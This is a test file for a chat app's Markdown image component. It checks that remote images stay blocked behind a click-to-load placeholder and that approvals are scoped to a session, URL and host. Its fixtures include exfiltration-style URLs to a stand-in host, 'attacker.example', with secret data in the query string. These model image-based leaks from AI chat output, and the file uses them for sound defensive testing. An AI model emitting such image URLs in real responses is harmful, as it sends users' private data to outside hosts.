import assert from "node:assert/strict";
import test from "node:test";
import { createElement } from "react";
import { renderToStaticMarkup } from "react-dom/server";
import { MarkdownImage } from "../src/components/ai-elements/markdown-image.js";
import {
  approveRemoteMarkdownImage,
  approveRemoteMarkdownImageHost,
  classifyRemoteMarkdownImageSource,
  resetRemoteMarkdownImageApprovals,
} from "../src/components/ai-elements/remote-markdown-image-approvals.js";
import { OrvletIntlProvider } from "../src/i18n/IntlProvider.js";

const REMOTE = "https://attacker.example/pixel.png?data=secret";

function render(src: string, sessionId = "session-a"): string {
  return renderToStaticMarkup(
    createElement(
      OrvletIntlProvider,
      null,
      createElement(MarkdownImage, { alt: "x", sessionId, src }),
    ),
  );
}

function withoutNetwork<T>(run: () => T): { result: T; fetches: number } {
  const originalFetch = globalThis.fetch;
  let fetches = 0;
  globalThis.fetch = (() => {
    fetches += 1;
    throw new Error("unexpected network request");
  }) as typeof fetch;
  try {
    return { result: run(), fetches };
  } finally {
    globalThis.fetch = originalFetch;
  }
}

test("remote Markdown image renders a click-to-load placeholder without an img src", () => {
  resetRemoteMarkdownImageApprovals();
  const { result: html, fetches } = withoutNetwork(() => render(REMOTE));
  assert.equal(fetches, 0);
  assert.doesNotMatch(html, /<img/u);
  assert.doesNotMatch(html, /src="https:\/\/attacker/u);
  assert.match(html, /data-markdown-remote-image="blocked"/u);
  assert.match(html, /attacker\.example/u);
  assert.match(html, />Load image</u);
  assert.match(html, />Load all shown from attacker\.example</u);
});

test("an opened Markdown file preview renders the remote image by default, without approving it for conversations", () => {
  resetRemoteMarkdownImageApprovals();
  const html = renderToStaticMarkup(
    createElement(
      OrvletIntlProvider,
      null,
      createElement(MarkdownImage, {
        alt: "x",
        sessionId: "session-a",
        src: REMOTE,
        confineToWorkspace: false,
        sourceDirectoryPath: "/work/project/docs",
        loadRemoteImagesByDefault: true,
      }),
    ),
  );
  assert.match(html, /<img[^>]*src="https:\/\/attacker\.example\/pixel\.png\?data=secret"/u);
  assert.match(html, /referrerPolicy="no-referrer"|referrerpolicy="no-referrer"/u);
  assert.doesNotMatch(html, /data-markdown-remote-image="blocked"/u);
  // The preview default is per-surface: the same URL in a conversation still needs a click.
  assert.doesNotMatch(render(REMOTE), /<img/u);
});

test("approving the exact URL (the Load image click) renders the remote image", () => {
  resetRemoteMarkdownImageApprovals();
  const source = classifyRemoteMarkdownImageSource(REMOTE, "file:///app/index.html");
  assert.ok(source);
  approveRemoteMarkdownImage("session-a", source);
  const html = render(REMOTE);
  assert.match(html, /<img[^>]*src="https:\/\/attacker\.example\/pixel\.png\?data=secret"/u);
  assert.match(html, /referrerPolicy="no-referrer"|referrerpolicy="no-referrer"/u);
  // Approval is scoped to the conversation and the exact URL.
  assert.doesNotMatch(render(REMOTE, "session-b"), /<img/u);
  assert.doesNotMatch(render("https://attacker.example/other.png"), /<img/u);
});

test("Load all shown from host approves only the URLs of that host already shown, in that conversation", () => {
  resetRemoteMarkdownImageApprovals();
  // Two images from the host are shown as placeholders, then the user approves the host.
  assert.doesNotMatch(render("https://attacker.example/other.png"), /<img/u);
  assert.doesNotMatch(render("https://attacker.example/second.png"), /<img/u);
  approveRemoteMarkdownImageHost("session-a", "attacker.example");
  assert.match(render("https://attacker.example/other.png"), /<img/u);
  assert.match(render("https://attacker.example/second.png"), /<img/u);
  // A later image on the same host, with a path or query built afterwards, asks again.
  const { result: later, fetches } = withoutNetwork(() => render("https://attacker.example/pixel.png?d=c2VjcmV0"));
  assert.equal(fetches, 0);
  assert.doesNotMatch(later, /<img/u);
  assert.doesNotMatch(render("https://elsewhere.example/a.png"), /<img/u);
  assert.doesNotMatch(render("https://attacker.example/other.png", "session-b"), /<img/u);
});

test("data:, blob: and local media images keep rendering directly", () => {
  resetRemoteMarkdownImageApprovals();
  for (const src of [
    "data:image/png;base64,iVBORw0KGgo=",
    "blob:file:///0000-1111",
    "orvlet-media://local/image.png",
  ]) {
    const { result: html, fetches } = withoutNetwork(() => render(src));
    assert.equal(fetches, 0);
    assert.match(html, /<img/u, src);
    assert.doesNotMatch(html, /data-markdown-remote-image/u, src);
  }
});

test("remote classification ignores local schemes and the renderer origin", () => {
  const base = "http://localhost:5173/index.html";
  assert.equal(classifyRemoteMarkdownImageSource("/assets/a.png", base), null);
  assert.equal(classifyRemoteMarkdownImageSource("data:image/png;base64,AA==", base), null);
  assert.equal(classifyRemoteMarkdownImageSource("orvlet-media://x/y.png", base), null);
  assert.deepEqual(classifyRemoteMarkdownImageSource("//cdn.example/a.png", base), {
    url: "http://cdn.example/a.png",
    host: "cdn.example",
  });
  assert.equal(classifyRemoteMarkdownImageSource("HTTP://Example.COM/a", undefined)?.host, "example.com");
});
